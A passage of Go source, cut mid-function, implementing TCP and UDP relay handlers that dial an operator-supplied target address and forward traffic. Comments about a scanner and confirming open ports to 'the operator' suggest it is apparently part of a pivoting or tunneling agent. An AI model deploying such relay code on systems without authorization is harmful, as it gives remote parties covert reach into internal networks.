	addrLen := binary.BigEndian.Uint16(lenBuf)
	if addrLen == 0 || addrLen > 512 {
		stream.Close()
		return
	}
	addrBuf := make([]byte, addrLen)
	if _, err := io.ReadFull(stream, addrBuf); err != nil {
		stream.Close()
		return
	}
	target := string(addrBuf)

	network := "tcp"
	if !strings.Contains(target, "[") {
		network = "tcp4"
	}
	// Use the scanner's timeout (2s on the dialer side, match here).
	conn, err := net.DialTimeout(network, target, 3*time.Second)
	if err != nil {
		// Signal closed/filtered — EOF causes the dialer to return error.
		stream.Close()
		return
	}
	defer conn.Close()
	relay.TuneConn(conn)

	// ACK: tell the operator the port is genuinely open.
	if _, err := stream.Write([]byte{0x01}); err != nil {
		stream.Close()
		return
	}

	done := make(chan struct{}, 2)
	go func() {
		defer func() { done <- struct{}{} }()
		relay.CopyBuffered(conn, stream)
		if tc, ok := conn.(interface{ CloseWrite() error }); ok {
			tc.CloseWrite()
		}
	}()
	go func() {
		defer func() { done <- struct{}{} }()
		relay.CopyBuffered(stream, conn)
		if tc, ok := stream.(interface{ CloseWrite() error }); ok {
			tc.CloseWrite()
		} else {
			stream.Close()
		}
	}()
	<-done
	time.Sleep(50 * time.Millisecond)
	conn.Close()
	stream.Close()
	<-done
}



func handleProxyStreamUDP(stream net.Conn) {
	defer stream.Close()

	// Read [addr_len:2][addr][payload_len:2][payload]
	addrLenBuf := make([]byte, 2)
	if _, err := io.ReadFull(stream, addrLenBuf); err != nil {
		return
	}
	addrLen := binary.BigEndian.Uint16(addrLenBuf)
	if addrLen == 0 || addrLen > 512 {
		return
	}
	addrBuf := make([]byte, addrLen)
	if _, err := io.ReadFull(stream, addrBuf); err != nil {
		return
	}
	target := string(addrBuf)

	payloadLenBuf := make([]byte, 2)
	if _, err := io.ReadFull(stream, payloadLenBuf); err != nil {
		return
	}
	payloadLen := binary.BigEndian.Uint16(payloadLenBuf)
	payload := make([]byte, payloadLen)
	if payloadLen > 0 {
		if _, err := io.ReadFull(stream, payload); err != nil {
			return
		}
	}

	// Dial UDP, send, receive.
	network := "udp"
	if !strings.Contains(target, "[") {
		network = "udp4"
	}
	conn, err := net.DialTimeout(network, target, 5*time.Second)
	if err != nil {
		// Write zero-length response to signal error.
		stream.Write([]byte{0x00, 0x00})
		return
	}
	defer conn.Close()

	conn.SetWriteDeadline(time.Now().Add(5 * time.Second))
	if _, err := conn.Write(payload); err != nil {
		stream.Write([]byte{0x00, 0x00})
		return
	}

	conn.SetReadDeadline(time.Now().Add(5 * time.Second))
	resp := make([]byte, 65535)
	n, err := conn.Read(resp)
	if err != nil {
		stream.Write([]byte{0x00, 0x00})
		return
	}

	// Write response: [resp_len:2][resp bytes]
	respHeader := make([]byte, 2)
	binary.BigEndian.PutUint16(respHeader, uint16(n))
	if _, err := stream.Write(respHeader); err != nil {
		fmt.Fprintf(os.Stderr, "[!] UDP proxy: write response header: %v\n", err)
		return
	}
	if _, err := stream.Write(resp[:n]); err != nil {
		fmt.Fprintf(os.Stderr, "[!] UDP proxy: write response: %v\n", err)
	}
}
